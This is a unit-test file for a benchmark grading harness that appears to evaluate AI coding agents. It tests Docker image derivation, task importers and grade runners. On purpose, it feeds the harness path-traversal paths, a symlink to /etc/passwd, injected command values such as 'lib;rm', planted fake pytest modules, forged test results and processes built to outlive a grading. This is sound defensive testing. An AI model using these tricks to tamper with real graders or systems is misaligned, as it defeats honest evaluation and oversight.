        for rel in ("pkg/__init__.py", "src/lib/__init__.py", "top.py", "bad-name/__init__.py",
                    "tests/test_x.py", "my-script.py", "docs/conf.py"):  # fmt: skip
            (root / rel).parent.mkdir(parents=True, exist_ok=True)
            (root / rel).write_text("")
        (root / "linked").symlink_to(root / "pkg")
        self.assertEqual(self.mod.mypy_targets(root), ["pkg", "top.py", "src/lib"])

    def test_mypy_targets_include_the_import_roots(self):
        root = Path(tempfile.mkdtemp())
        for rel in ("py-polars/src/polars/__init__.py", "py-polars/src/mod.py",
                    "py-polars/tests/test_x.py", "elsewhere/pkg/__init__.py",
                    "elsewhere/sub/pkg/__init__.py", "src/single.py"):  # fmt: skip
            (root / rel).parent.mkdir(parents=True, exist_ok=True)
            (root / rel).write_text("")
        (root / "linkroot").symlink_to(root / "elsewhere")
        self.assertEqual(self.mod.mypy_targets(root), [])
        roots = ("py-polars/src", ".", "py-polars/src")
        want = ["py-polars/src/mod.py", "py-polars/src/polars"]
        self.assertEqual(self.mod.mypy_targets(root, roots), want)
        # src/ alone is looked in for packages; as an import root, for its modules too.
        self.assertEqual(self.mod.mypy_targets(root, ("src",)), ["src/single.py"])
        # A root the patch turned into a link, one that passes through a link, or one that
        # leaves the tree, is not looked in.
        bad_roots = ("linkroot", "linkroot/.", "linkroot/sub", "/etc", f"../{root.name}/elsewhere")
        for bad in bad_roots:
            self.assertEqual(self.mod.mypy_targets(root, (bad,)), [], bad)

    def test_added_suppressions(self):
        patch = "+++ b/x.py\n+x = 1  # type: ignore[assignment]\n+# noqa\n-y  # noqa\n+z = 2\n"
        self.assertEqual(grade.added_suppressions(patch), 2)


class DerivedImageTests(unittest.TestCase):
    def test_dockerfile_copies_and_sets_env_only(self):
        env = json.dumps(["PATH=/usr/bin:/bin", "HOME=/work/home"]).encode()
        with (
            mock.patch.object(images.sandbox, "image_id", return_value="sha256:x"),
            mock.patch.object(images.sandbox, "image_has", return_value=False),
            mock.patch.object(images.sandbox, "docker", return_value=mock.Mock(stdout=env)),
        ):
            text = images._derived_dockerfile("reg/img@sha256:" + "a" * 64, ("/opt/venv/bin",))
            with self.assertRaises(BenchError):
                images._derived_dockerfile("reg/img@sha256:" + "a" * 64, ("/opt/../etc",))
        instructions = [ln.split()[0] for ln in text.splitlines() if ln and ln[0] != "#"]
        self.assertEqual(
            set(instructions), {"FROM", "COPY", "ENV", "HEALTHCHECK", "USER", "WORKDIR"}
        )
        self.assertIn("\nHEALTHCHECK NONE\n", text)
        self.assertIn('ENV PATH="/opt/claude:/opt/codex/bin:/opt/venv/bin:/usr/bin:/bin"', text)
        self.assertIn("FROM swe-bench-src:", text)
        self.assertIn('ENV PYTHONPATH="/work/repo"', text)

    def test_pythonpath_is_the_import_roots_in_the_tree(self):
        env = json.dumps(["PATH=/usr/bin:/bin", "PYTHONPATH=/app"]).encode()
        src = "reg/img@sha256:" + "a" * 64
        with (
            mock.patch.object(images.sandbox, "image_id", return_value="sha256:x"),
            mock.patch.object(images.sandbox, "image_has", return_value=False),
            mock.patch.object(images.sandbox, "docker", return_value=mock.Mock(stdout=env)),
        ):
            # The default leaves the text, and so every existing derived image's tag, unchanged.
            self.assertEqual(images._derived_dockerfile(src, ()),
                             images._derived_dockerfile(src, (), (".",)))  # fmt: skip
            text = images._derived_dockerfile(src, (), ("py-polars/src", "."))
            for bad in ((), ("../hidden",), ("/etc",), ('a"\nRUN x',), ("src\n",)):
                with self.assertRaises(BenchError, msg=bad):
                    images._derived_dockerfile(src, (), bad)
        self.assertIn('ENV PYTHONPATH="/work/repo/py-polars/src:/work/repo"\n', text)
        self.assertNotIn("/app", text)

    def test_git_history_in_the_image_is_closed(self):
        env = json.dumps(["PATH=/usr/bin:/bin"]).encode()
        src = "reg/img@sha256:" + "a" * 64
        text = {}
        for has in (False, True):
            with (
                mock.patch.object(images.sandbox, "image_id", return_value="sha256:x"),
                mock.patch.object(images.sandbox, "image_has", return_value=has) as image_has,
                mock.patch.object(images.sandbox, "docker", return_value=mock.Mock(stdout=env)),
            ):
                text[has] = images._derived_dockerfile(src, ())
            image_has.assert_called_once_with(src, "/app/.git")
        # An image without the folder keeps its Dockerfile, and so its derived image's tag.
        self.assertNotIn("closed", text[False])
        self.assertEqual(text[True].replace("COPY closed/ /app/\n", ""), text[False])

        def build(ctx, tag, **kw):
            closed = ctx / "closed"
            self.assertEqual([p.name for p in closed.iterdir()], [".git"])
            self.assertEqual((closed / ".git").stat().st_mode & 0o7777, 0o700)
            self.assertEqual(list((closed / ".git").iterdir()), [])
            return "sha256:new"

        with (
            mock.patch.object(images, "_derived_dockerfile", return_value=text[True]),
            mock.patch.object(
                images.sandbox, "image_id",
                side_effect=lambda ref: None if ref.startswith("swe-bench-task") else "id",
            ),
            mock.patch.object(images.sandbox, "docker", return_value=mock.Mock(stdout=b"null")),
            mock.patch.object(images.sandbox, "image_build", side_effect=build) as built,
        ):  # fmt: skip
            images.derive(src)
        built.assert_called_once()

    def test_image_has_reads_a_container_that_never_starts(self):
        bin_dir = Path(tempfile.mkdtemp())
        calls = bin_dir / "calls"
        stub = bin_dir / "docker"
        for i, (reply, want) in enumerate((
            ("yes x", True),  # endless output: the copy must be cut short
            ("echo Error: Could not find the file /app/.git in container c1 >&2; exit 1", False),
            ("echo Error: no such container >&2; exit 1", BenchError),
        )):  # fmt: skip
            stub.write_text(
                f'#!/bin/sh\necho "$@" >> {calls}\ncase "$1" in\n'
                f"create) echo c1;;\ncp) {reply};;\nesac\n"
            )
            stub.chmod(0o755)
            calls.write_text("")
            with mock.patch.object(images.sandbox, "docker_bin", return_value=str(stub)):
                if want is BenchError:
                    with self.assertRaisesRegex(BenchError, "no such container"):
                        images.sandbox.image_has(f"image-{i}", "/app/.git")
                else:
                    self.assertIs(images.sandbox.image_has(f"image-{i}", "/app/.git"), want)
            self.assertEqual(
                [c.split()[0] for c in calls.read_text().splitlines()], ["create", "cp", "rm"]
            )

    def test_task_fields(self):
        root = Path(tempfile.mkdtemp()) / "hello"
        shutil.copytree(REPO_ROOT / "tasks" / "starter" / "hello", root)
        doc = (root / "task.yaml").read_text()
        for extra, ok in (
            ("env_path: [/opt/venv/bin]\n", True),
            ("env_path: [opt/venv]\n", False),
            ("env_path: [/opt/../etc]\n", False),
        ):
            (root / "task.yaml").write_text(doc + extra)
            if ok:
                self.assertEqual(load_task(root).env_path, ("/opt/venv/bin",))
            else:
                with self.assertRaises(BenchError, msg=extra):
                    load_task(root)
        for image, ok in (("x@sha256:" + "b" * 64, True), ("x:latest", False)):
            (root / "task.yaml").write_text(
                doc.replace("  timeout_s:", f"  image: {image}\n  timeout_s:")
            )
            if ok:
                self.assertEqual(load_task(root).grade.image, image)
            else:
                with self.assertRaises(BenchError):
                    load_task(root)

    def test_python_path_names_directories_of_the_repo(self):
        root = Path(tempfile.mkdtemp()) / "hello"
        shutil.copytree(REPO_ROOT / "tasks" / "starter" / "hello", root)
        (root / "repo" / "py-polars" / "src").mkdir(parents=True)
        (root / "repo" / "py-polars" / "src" / "m.py").write_text("")
        own = "image: x@sha256:" + "b" * 64
        doc = re.sub(r"(?m)^image: base.*$", own, (root / "task.yaml").read_text())
        doc = re.sub(r"(?m)^base_sha256: .*$", f"base_sha256: {tree_sha256(root / 'repo')}", doc)
        (root / "task.yaml").write_text(doc)
        self.assertEqual(load_task(root).python_path, (".",))
        # Each refusal names the check that made it, so a case can't pass on a later check.
        shape, missing = "entries must be directories of repo/", "is not a directory of repo/"
        for extra, want in (
            ("python_path: [py-polars/src]\n", ("py-polars/src",)),
            ("python_path: [py-polars/src, .]\n", ("py-polars/src", ".")),
            ("python_path: []\n", (".",)),
            ("python_path: [../hidden]\n", shape),
            ("python_path: [/work/repo]\n", shape),
            ("python_path: [py-polars/missing]\n", missing),
            ("python_path: [py-polars/src/m.py]\n", missing),
            ("python_path: [py-polars/src, py-polars/src]\n", "distinct entries"),
            ('python_path: ["py-polars/src\\n"]\n', shape),  # a newline, in YAML
            ("python_path: [.hidden]\n", shape),
        ):
            (root / "task.yaml").write_text(doc + extra)
            if isinstance(want, tuple):
                self.assertEqual(load_task(root).python_path, want, extra)
            else:
                with self.assertRaisesRegex(BenchError, re.escape(want), msg=extra):
                    load_task(root)
        # A task on the bench base image gets no derived image, so the field would be ignored.
        base_doc = doc.replace(own, "image: base")
        (root / "task.yaml").write_text(base_doc + "python_path: [py-polars/src]\n")
        with self.assertRaisesRegex(BenchError, "needs the task's own image"):
            load_task(root)


class Nl2RepoImporterTests(unittest.TestCase):
    def test_restore_paths_and_spec_edits(self):
        from bench.importers import nl2repo_pro as n

        sh = 'x\nrestore_dirs=(\n  "a/b"\n  c/tests\n)\nrestore_files=(\n  conftest.py\n)\n'
        self.assertEqual(n._restore_paths(sh), ["a/b", "c/tests", "conftest.py"])
        with self.assertRaises(UnsafePathError):
            n._restore_paths('restore_dirs=(\n  "../x"\n)\nrestore_files=(\n)\n')
        with self.assertRaises(BenchError):
            n._restore_paths("restore_dirs=(\n  a\n)\n")

    def test_suite_settings(self):
        from bench.importers import nl2repo_pro as n

        cases = {
            'export PYTHONPATH="$TREE_DIR${PYTHONPATH:+:$PYTHONPATH}"': "$TREE_DIR",
            'export PYTHONPATH="$TREE_DIR/src:$TREE_DIR${PYTHONPATH:+:$PYTHONPATH}"': (
                "$TREE_DIR/src:$TREE_DIR"
            ),
        }
        for line, want in cases.items():
            self.assertEqual(n.PYTHONPATH_RE.match(line).group(1), want)
        for bad in ('export PYTHONPATH="/etc:$TREE_DIR${PYTHONPATH:+:$PYTHONPATH}"',
                    'export PYTHONPATH="$TREE_DIR;rm${PYTHONPATH:+:$PYTHONPATH}"'):  # fmt: skip
            self.assertIsNone(n.PYTHONPATH_RE.match(bad))
        self.assertEqual(n.CASE_TIMEOUT_RE.search("x\nTEST_CASE_TIMEOUT_SEC=30\n").group(1), "30")
        graded, sel, feats, emptied = n._exclude(
            ["a", "b", "c"], ["a", "b", "c", "d"], {"f1": ["a", "b"], "f2": ["c"]}, {"b", "c"}
        )
        self.assertEqual((graded, sel, feats, emptied), (["a"], ["a", "d"], {"f1": ["a"]}, ["f2"]))
        with self.assertRaises(BenchError):
            n._exclude(["a"], ["a"], {"f1": ["a"]}, {"zz"})
        moved = n._relocate("t.py::test_x[file:///root/repo/a-/root/repo]")
        self.assertEqual(moved, "t.py::test_x[file:///work/repo/a-/work/repo]")


class RoadmapImporterTests(unittest.TestCase):
    IMAGE = "docker.io/org/roadmapbench-lib-1.0-roadmap@sha256:" + "c" * 64

    @staticmethod
    def _tar(entries) -> bytes:
        buf = io.BytesIO()
        with tarfile.open(fileobj=buf, mode="w") as tf:
            for name, kind, data in entries:
                info = tarfile.TarInfo(name)
                if kind == "dir":
                    info.type, info.mode = tarfile.DIRTYPE, 0o755
                elif kind == "link":
                    info.type, info.linkname = tarfile.SYMTYPE, data
                else:
                    info.size = len(data)
                tf.addfile(info, io.BytesIO(data) if kind == "file" else None)
        return buf.getvalue()

    def _docker(self, tar: bytes):
        def call(*args, **kw):
            out = {"create": b"ctr\n", "cp": tar}.get(args[0], b"")
            return mock.Mock(stdout=out, returncode=0)

        return mock.patch.object(images.sandbox, "docker", side_effect=call)

    def test_base_tree_keeps_regular_files_without_git(self):
        from bench.importers import roadmapbench as r

        tar = self._tar([
            ("app", "dir", None), ("app/pkg", "dir", None), ("app/pkg/a.py", "file", b"x = 1\n"),
            ("app/.git", "dir", None), ("app/.git/config", "file", b"[core]\n"),
            ("app/link", "link", "/etc/passwd"), ("other/b.py", "file", b"y\n"),
        ])  # fmt: skip
        dest = Path(tempfile.mkdtemp())
        with self._docker(tar):
            r._base_tree(self.IMAGE, dest)
        self.assertEqual(sorted(str(p.relative_to(dest)) for p in dest.rglob("*")),
                         ["pkg", "pkg/a.py"])  # fmt: skip
        with self._docker(self._tar([("app/../evil.py", "file", b"x\n")])):
            with self.assertRaises(tarfile.FilterError):
                r._base_tree(self.IMAGE, Path(tempfile.mkdtemp()))

    def _source(self) -> Path:
        src = Path(tempfile.mkdtemp()) / "lib-1.0-roadmap"
        for rel, text in {
            "task.toml": '[metadata]\nname = "lib-1.0-roadmap"\n'
            '[environment]\ndocker_image = "org/roadmapbench-lib-1.0-roadmap"\n',
            "instruction.md": "# Roadmap\n",
            "tests/test.sh": "#!/bin/bash\n",
            "tests/test_01_core.py": "def test_a():\n    pass\n",
            "tests/test_02_extra.py": "def test_b():\n    pass\n",
            "tests/helper.py": "",
            "solution/changes.patch": "",
        }.items():
            (src / rel).parent.mkdir(parents=True, exist_ok=True)
            (src / rel).write_text(text)
        return src

    def test_convert_checks_image_and_writes_one_feature_per_target(self):
        from bench.importers import roadmapbench as r

        src, root = self._source(), Path(tempfile.mkdtemp())
        kw = {"suite": "roadmap", "grade_timeout_s": 600, "file_timeout_s": 300,
              "wall_minutes": 60, "dest_root": root}  # fmt: skip
        fill = mock.patch.object(r, "_base_tree", lambda image, d: (d / "lib.py").write_text(""))
        with fill, mock.patch.object(r, "_image_env", return_value=["PYTHONPATH=/app:"]):
            dest = r.convert(src, image=self.IMAGE, package="lib", **kw)
            for image, package in ((self.IMAGE.replace("lib-1.0", "other"), "lib"),
                                   (self.IMAGE.split("@")[0], "lib"),
                                   (self.IMAGE, "lib;rm")):  # fmt: skip
                with self.assertRaises(BenchError):
                    r.convert(src, image=image, package=package, **kw)
        t = load_task(dest)
        self.assertEqual(t.id, "lib-1.0")
        self.assertEqual(t.grade.fail_to_pass, ("test_01_core.py", "test_02_extra.py"))
        self.assertEqual(dict(t.grade.features), {"target-01": ("test_01_core.py",),
                                                  "target-02": ("test_02_extra.py",)})  # fmt: skip
        self.assertEqual((dest / "hidden" / "pytest.ini").read_text(), "[pytest]\n")
        self.assertFalse((dest / "hidden" / "helper.py").exists())
        self.assertEqual(t.python_path, (".",))
        cfg = json.loads((dest / "hidden" / "run_tests.json").read_text())
        self.assertEqual(cfg["python_path"], ["."])

    def test_import_roots_are_the_images_pythonpath_under_app(self):
        from bench.importers import roadmapbench as r

        for value, want in (
            ("/app/py-polars/src:", ["py-polars/src"]),
            ("/app:", ["."]),
            ("/app/:/app/src/:/app/src", [".", "src"]),
            (None, ["."]),
        ):
            env = ["PATH=/usr/bin"] + ([f"PYTHONPATH={value}"] if value is not None else [])
            self.assertEqual(r.import_roots(self.IMAGE, env), want, value)
        for value in ("/usr/lib/python3", "/application", "/app/../etc", "/app/a//b",
                      "/app/.venv", "/app/a b", ":".join(f"/app/d{i}" for i in range(9)),
                      ):  # fmt: skip
            with self.assertRaises(BenchError, msg=value):
                r.import_roots(self.IMAGE, [f"PYTHONPATH={value}"])
        for value in ("/usr/lib/python3", "/application", "/app:/opt/site"):
            with self.assertRaisesRegex(BenchError, "outside /app", msg=value):
                r.import_roots(self.IMAGE, [f"PYTHONPATH={value}"])
        with self.assertRaises(BenchError):
            r.import_roots(self.IMAGE, ["PYTHONPATH=/app", "PYTHONPATH=/app/src"])

    def test_convert_finds_the_package_under_an_import_root(self):
        from bench.importers import roadmapbench as r

        src, root = self._source(), Path(tempfile.mkdtemp())
        kw = {"suite": "roadmap", "grade_timeout_s": 600, "file_timeout_s": 300,
              "wall_minutes": 60, "dest_root": root, "image": self.IMAGE}  # fmt: skip

        def tree(image, d):
            (d / "py-lib" / "src" / "lib").mkdir(parents=True)
            (d / "py-lib" / "src" / "lib" / "__init__.py").write_text("")

        def env(*entries):
            return mock.patch.object(r, "_image_env", return_value=list(entries))

        with mock.patch.object(r, "_base_tree", tree):
            with env("PYTHONPATH=/app/py-lib/src:"):
                dest = r.convert(src, package="lib", **kw)
                self.assertEqual(load_task(dest).python_path, ("py-lib/src",))
                cfg = json.loads((dest / "hidden" / "run_tests.json").read_text())
                self.assertEqual(cfg["python_path"], ["py-lib/src"])
                for package in ("other", "src"):  # not under the root, or not a package
                    with self.assertRaises(BenchError, msg=package):
                        r.convert(src, package=package, **kw)
            for entries in ((), ("PYTHONPATH=/app/py-lib/missing",)):
                with env(*entries), self.assertRaises(BenchError, msg=entries):
                    r.convert(src, package="lib", **kw)


class RunnerCase(unittest.TestCase):
    """A grade runner in a virtual environment that holds the self-tests' stand-in for pytest. What
    needs the grading container's read-only mounts is in `bench selftest --only python`."""

    RUNNER: Path
    # Leaves a process in a session of its own that holds every descriptor it got.
    LEAVE = """
import os, sys, time
if os.fork() == 0:
    os.setsid()
    if os.fork() == 0:
        import ctypes
        ctypes.CDLL(None).prctl(15, b") R 1 \\xff", 0, 0, 0)  # a name that is hard to parse
        with open("alive", "w") as f:
            f.write(str(os.getpid()))
        time.sleep(30)
    os._exit(0)
while not os.path.exists("alive") or not open("alive").read():
    time.sleep(0.01)
"""

    @classmethod
    def setUpClass(cls):
        td = tempfile.TemporaryDirectory()
        cls.addClassCleanup(td.cleanup)
        venv.create(td.name, symlinks=True, with_pip=False)
        cls.python = str(Path(td.name, "bin", "python"))
        site = subprocess.run(
            [cls.python, "-I", "-c", "import sysconfig; print(sysconfig.get_path('purelib'))"],
            capture_output=True, text=True, check=True,
        ).stdout.strip()  # fmt: skip
        stand_in = REPO_ROOT / "tasks" / "security" / "images" / "pytest-stand-in" / "pytest.py"
        shutil.copyfile(stand_in, Path(site, "pytest.py"))

    def _kill_left(self) -> None:
        with contextlib.suppress(OSError, ValueError):
            os.kill(int((self.repo / "alive").read_text()), 9)

    def _runner(self, *changes: tuple[str, str]) -> str:
        text = self.RUNNER.read_text()
        for old, new in changes:
            self.assertEqual(text.count(old), 1, old)
            text = text.replace(old, new)
        return text

    def _run(self, work: Path, runner: str) -> dict[str, str]:
        """Run the runner over work/repo and work/hidden, and return the outcomes it reports."""
        self.repo, hidden = work / "repo", work / "hidden"
        self.addCleanup(self._kill_left)
        (hidden / "run_tests.py").write_text(runner)
        # The log goes to a file, as in a grading, so a process left behind can't hold it open.
        with tempfile.TemporaryFile() as report, (work / "log").open("wb") as log:
            t0 = time.monotonic()
            cp = subprocess.run(
                [self.python, "-I", str(hidden / "run_tests.py"), str(report.fileno())],
                cwd=self.repo, pass_fds=(report.fileno(),), stdout=log, stderr=log,
                timeout=60, check=False,
                env={"PATH": os.environ["PATH"], "HOME": str(work), "BENCH_HIDDEN": str(hidden)},
            )  # fmt: skip
            self.seconds = time.monotonic() - t0
            report.seek(0)
            data = report.read()
        self.log, self.code = (work / "log").read_text(), cp.returncode
        self.assertTrue(data, self.log)
        return json.loads(data)["tests"]

    def _work(self, *folders: str) -> Path:
        td = tempfile.TemporaryDirectory()
        self.addCleanup(td.cleanup)
        for folder in ("repo", "hidden", *folders):
            Path(td.name, folder).mkdir()
        return Path(td.name)


class RoadmapRunnerTests(RunnerCase):
    """The grade runner of a RoadmapBench Python task."""

    RUNNER = REPO_ROOT / "bench" / "importers" / "roadmap_run_tests.py"

    PATHS = """
import os, subprocess, sys

HERE = os.getcwd()


def test_path():
    import lib
    assert lib.__file__ == os.path.join(HERE, "lib.py")
    assert sys.path[1:3] == ["", HERE]  # behind the test file's own directory


def test_child():
    code = "import lib; print(lib.__file__)"
    out = subprocess.run([sys.executable, "-c", code], cwd="/", capture_output=True, text=True)
    assert out.stdout.strip() == os.path.join(HERE, "lib.py"), out.stderr


def test_hash_seed():
    assert sys.flags.hash_randomization == 0
"""

    def _grade(self, files: dict[str, str], runner: str | None = None, lib: str = "") -> dict:
        work = self._work()
        (work / "repo" / "lib.py").write_text(lib)
        for name, text in files.items():
            (work / "hidden" / name).write_text(text)
        cfg = {"files": list(files), "package": "lib", "file_timeout_s": 20}
        (work / "hidden" / "run_tests.json").write_text(json.dumps(cfg))
        got = self._run(work, runner or self.RUNNER.read_text())
        self.assertEqual(self.code, 0, self.log)
        return got

    def test_each_target_reports_its_own_tests(self):
        got = self._grade({
            "test_01_a.py": "def test_x():\n    pass\n\n\ndef test_y():\n    raise ValueError\n",
            "test_02_b.py": "import os\n\nos._exit(3)\n",
            "test_03_c.py": "def test_z():\n    pass\n",
        })  # fmt: skip
        self.assertEqual(got, {"test_01_a.py::test_x": "pass", "test_01_a.py::test_y": "fail",
                               "test_03_c.py::test_z": "pass"})  # fmt: skip
        self.assertIn("test_02_b.py: exit 3, 0 results", self.log)

    def test_a_process_left_behind_is_dead_before_the_next_target(self):
        got = self._grade({
            "test_01_a.py": f"def test_x():\n    exec({self.LEAVE!r}, {{}})\n",
            "test_02_b.py": "import os\n\n\ndef test_gone():\n"
                            "    assert not os.path.exists('/proc/' + open('alive').read())\n",
        })  # fmt: skip
        self.assertEqual(got, {"test_01_a.py::test_x": "pass", "test_02_b.py::test_gone": "pass"})
        # It held the pipe its target reports through, which must not make the runner wait.
        self.assertLess(self.seconds, 9)

    def test_no_target_runs_beside_a_process_that_will_not_end(self):
        got = self._grade(
            {"test_01_a.py": "def test_x():\n    pass\n"},
            self._runner(("timeout_s: float = 10", "timeout_s: float = 0")),
        )
        self.assertEqual(got, {})
        self.assertIn("test_01_a.py: not run, nor any later target", self.log)

    def test_a_process_that_will_not_end_costs_only_the_later_targets(self):
        got = self._grade(
            {
                "test_01_a.py": "def test_x():\n    pass\n",
                "test_02_b.py": f"def test_y():\n    exec({self.LEAVE!r}, {{}})\n",
                "test_03_c.py": "def test_z():\n    pass\n",
            },
            # It outlives every try to kill it, and holds the pipe its target reports through.
            self._runner(("timeout_s: float = 10", "timeout_s: float = 1"),
                         ("os.kill(pid, 9)", "os.kill(pid, 0)")),
        )  # fmt: skip
        self.assertEqual(got, {"test_01_a.py::test_x": "pass", "test_02_b.py::test_y": "pass"})
        self.assertIn("test_03_c.py: not run, nor any later target", self.log)
        self.assertLess(self.seconds, 15)

    def test_an_import_that_leaves_a_process_or_never_ends_costs_no_target(self):
        target = {"test_01_a.py": "def test_x():\n    pass\n"}
        got = self._grade(target, lib=self.LEAVE)
        self.assertEqual(got, {"test_01_a.py::test_x": "pass"})
        self.assertIn(f"lib imports from: {self.repo / 'lib.py'}", self.log)
        self.assertLess(self.seconds, 9)
        got = self._grade(target, self._runner(("timeout_s: int = 300", "timeout_s: int = 1")),
                          lib="import time\n\ntime.sleep(40)\n")  # fmt: skip
        self.assertEqual(got, {"test_01_a.py::test_x": "pass"})
        self.assertIn("lib imports from: nowhere within 1 s", self.log)

    def test_a_module_planted_in_the_tree_does_not_replace_pytest(self):
        fake = "import sys\n\nsys.modules['pytest'] = sys.modules[__name__]\n"
        for name in ("pytest.py", "json.py", "sitecustomize.py"):
            with self.subTest(name):
                got = self._grade({
                    "test_01_a.py": f"def test_x():\n    open({name!r}, 'w').write({fake!r})\n",
                    "test_02_b.py": "def test_y():\n    raise ValueError\n",
                })  # fmt: skip
                self.assertEqual(got, {"test_01_a.py::test_x": "pass",
                                       "test_02_b.py::test_y": "fail"})  # fmt: skip

    def test_a_target_and_what_it_starts_import_the_tree_first(self):
        """The tree is kept off the path only until pytest is loaded."""
        got = self._grade({"test_01_a.py": self.PATHS})
        self.assertEqual(set(got.values()), {"pass"}, self.log)
        self.assertEqual(len(got), 3)


class NL2RepoRunnerTests(RunnerCase):
    """The grade runner of an NL2Repo-Pro task."""

    RUNNER = REPO_ROOT / "bench" / "importers" / "nl2repo_run_tests.py"
    PASS = "def test_x():\n    pass\n"

    def _grade(self, files: dict[str, str], *changes: tuple[str, str], build: str = "",
               keep: tuple[str, ...] = ()) -> dict[str, str]:  # fmt: skip
        """`files` are the hidden tests. Each has a test_x, unless `keep` names the tests."""
        work = self._work("source", "plugin")
        (work / "plugin" / "nl2repo_deadline.py").write_text("")
        (work / "source.toml").write_text("")
        (work / "repo" / "build.py").write_text(build)
        (work / "install.sh").write_text(f'exec {self.python} "$TREE_DIR/build.py"\n')
        for name, text in files.items():
            path = work / "source" / "tests" / name
            path.parent.mkdir(exist_ok=True)
            path.write_text(text)
        cfg = {
            "tests_root": str(work / "source"), "pytest_config": str(work / "source.toml"),
            "python": self.python, "site_packages": "lib", "install": str(work / "install.sh"),
            "pythonpath": ["."], "plugin_dir": str(work / "plugin"), "case_timeout_s": 5,
            "restore": ["tests"], "plugins": [], "env": {},
        }  # fmt: skip
        hidden = work / "hidden"
        (hidden / "run_tests.json").write_text(json.dumps(cfg))
        keep = keep or tuple(f"tests/{name}::test_x" for name in files)
        (hidden / "selection.json").write_text(json.dumps(keep))
        return self._run(work, self._runner(*changes))

    def test_a_build_that_leaves_a_process_or_never_ends_costs_no_test(self):
        for build, change in (
            (self.LEAVE, ()),
            ("import time\n\ntime.sleep(40)\n",
             (("INSTALL_TIMEOUT_S = 900", "INSTALL_TIMEOUT_S = 1"),)),
        ):  # fmt: skip
            got = self._grade({"test_a.py": self.PASS}, *change, build=build)
            self.assertEqual((got, self.code), ({"tests/test_a.py::test_x": "pass"}, 0), self.log)
            self.assertLess(self.seconds, 9)
        self.assertIn("install stopped after 1 s", self.log)

    def test_a_process_that_will_not_end_costs_only_the_later_files(self):
        got = self._grade(
            {"test_a.py": self.PASS,
             "test_b.py": f"def test_x():\n    exec({self.LEAVE!r}, {{}})\n",
             "test_c.py": self.PASS},
            ("timeout_s: float = 10", "timeout_s: float = 1"),
            ("os.kill(pid, 9)", "os.kill(pid, 0)"),
        )  # fmt: skip
        self.assertEqual(got, dict.fromkeys(["tests/test_a.py::test_x", "tests/test_b.py::test_x"],
                                            "pass"))  # fmt: skip
        self.assertIn("tests/test_c.py: not run to its end, nor any later file", self.log)
        self.assertEqual(self.code, 1)

    def test_hidden_files_that_cannot_be_put_back_stop_the_later_files(self):
        """A mode-000 directory can't be deleted by a plain walk."""
        lock = (
            "import os\n\n\ndef test_x():\n"
            "    os.makedirs('tests/d/e')\n    os.chmod('tests/d', 0)\n"
        )
        got = self._grade({"test_a.py": lock, "test_b.py": self.PASS})
        self.assertEqual((got, self.code), ({"tests/test_a.py::test_x": "pass"}, 1), self.log)
        self.assertIn("can't be put back", self.log)

    def test_a_file_reports_only_its_own_tests_and_the_first_result_stands(self):
        forge = """
import json, os


def test_x():
    for fd in range(3, 20):
        for test in ("test_a.py::test_x", "test_b.py::test_x", "test_a.py::test_other"):
            try:
                os.write(fd, (json.dumps(["pass", "tests/" + test]) + "\\n[1]\\n{}\\n").encode())
            except OSError:
                pass
    raise ValueError
"""
        got = self._grade(
            {"test_a.py": forge, "test_b.py": "def test_x():\n    raise ValueError\n"}
        )
        # Its own test it can forge: that is code in the test's own process (DESIGN §6).
        self.assertEqual(
            got, {"tests/test_a.py::test_x": "pass", "tests/test_b.py::test_x": "fail"}
        )

    def test_a_test_that_ends_its_process_is_an_error_and_restarts_are_limited(self):
        dies = "import os\n\n\ndef test_x():\n    os._exit(0)\n\n\ndef test_y():\n    pass\n"
        files = {"test_a.py": dies, "test_b.py": dies, "test_c.py": self.PASS}
        keep = tuple(f"tests/test_{f}.py::test_{t}" for f in "ab" for t in "xy")
        keep += ("tests/test_c.py::test_x",)
        got = self._grade(files, keep=keep)
        self.assertEqual(got, {k: "error" if k in (keep[0], keep[2]) else "pass" for k in keep})
        self.assertEqual(self.code, 0, self.log)
        got = self._grade(files, ("MAX_RESTARTS = 25", "MAX_RESTARTS = 1"), keep=keep)
        self.assertEqual(got, {keep[0]: "error", keep[1]: "pass", keep[2]: "error"})
        self.assertIn("stopped after 1 restarts", self.log)
        self.assertEqual(self.code, 1)

    def test_a_file_that_does_not_import_costs_only_itself(self):
        got = self._grade({"test_a.py": "raise ValueError\n", "test_b.py": self.PASS})
        self.assertEqual((got, self.code), ({"tests/test_b.py::test_x": "pass"}, 0), self.log)

    def test_a_grading_timeout_keeps_the_results_so_far(self):
        """Each one was compared before it counted, so a test that changed a file is an error."""
        slow = "import time\n\n\ndef test_x():\n    {}\n\n\ndef test_y():\n    time.sleep(3)\n"
        keep = ("tests/test_a.py::test_x", "tests/test_a.py::test_y")
        # Ends the runner at its first report, as a grading timeout would.
        stop = (
            "            save(dict(outcomes.got))",
            "            save(dict(outcomes.got))\n            os._exit(9)",
        )
        every = ("SAVE_EVERY_S = 10", "SAVE_EVERY_S = 1.5")
        for does, want in (("pass", "pass"), ("open(__file__, 'a').write('#')", "error")):
            got = self._grade({"test_a.py": slow.format(does)}, stop, every, keep=keep)
            self.assertEqual(got, {keep[0]: want})

    def test_a_file_changed_outside_a_test_costs_every_test_of_its_process(self):
        change = "open(__file__, 'a').write('#')"
        tests = "\n\ndef test_x():\n    pass\n\n\ndef test_y():\n    pass\n"
        keep = tuple(f"tests/test_{f}.py::test_{t}" for f in "ab" for t in "xy")
        for code, when in (
            (change, "before the first test"),
            (f"import atexit\n\natexit.register(lambda: {change})", "after the last test"),
        ):
            got = self._grade({"test_a.py": code + tests, "test_b.py": tests}, keep=keep)
            self.assertEqual(got, {k: "error" if "test_a" in k else "pass" for k in keep})
            self.assertIn(f"none of its tests count: changed tests/test_a.py {when}", self.log)

    def test_noise_in_the_report_pipe_hides_no_change_and_does_not_stop_the_run(self):
        noise = """
import os


def test_x():
    open(__file__, "a").write("#")
    for fd in range(3, 20):
        try:
            os.write(fd, b"noise\\n")
        except OSError:
            pass
"""
        got = self._grade({"test_a.py": noise, "test_b.py": self.PASS})
        self.assertEqual(
            got, {"tests/test_a.py::test_x": "error", "tests/test_b.py::test_x": "pass"}
        )
        self.assertLess(self.seconds, 9)


class FunctionRunnerTests(RunnerCase):
    """The grade runner of a Terminal-Bench task."""

    RUNNER = REPO_ROOT / "bench" / "importers" / "function_run_tests.py"

    def _grade(self, tests: str, *changes: tuple[str, str]) -> dict[str, str]:
        work = self._work()
        (work / "hidden" / "tests.py").write_text(tests)
        (work / "hidden" / "support.py").write_text("print('source')\n")
        cfg = {"module": "tests.py", "copy_to_repo": ["support.py"]}
        (work / "hidden" / "run_tests.json").write_text(json.dumps(cfg))
        got = self._run(work, self._runner(*changes))
        self.assertEqual(self.code, 0, self.log)
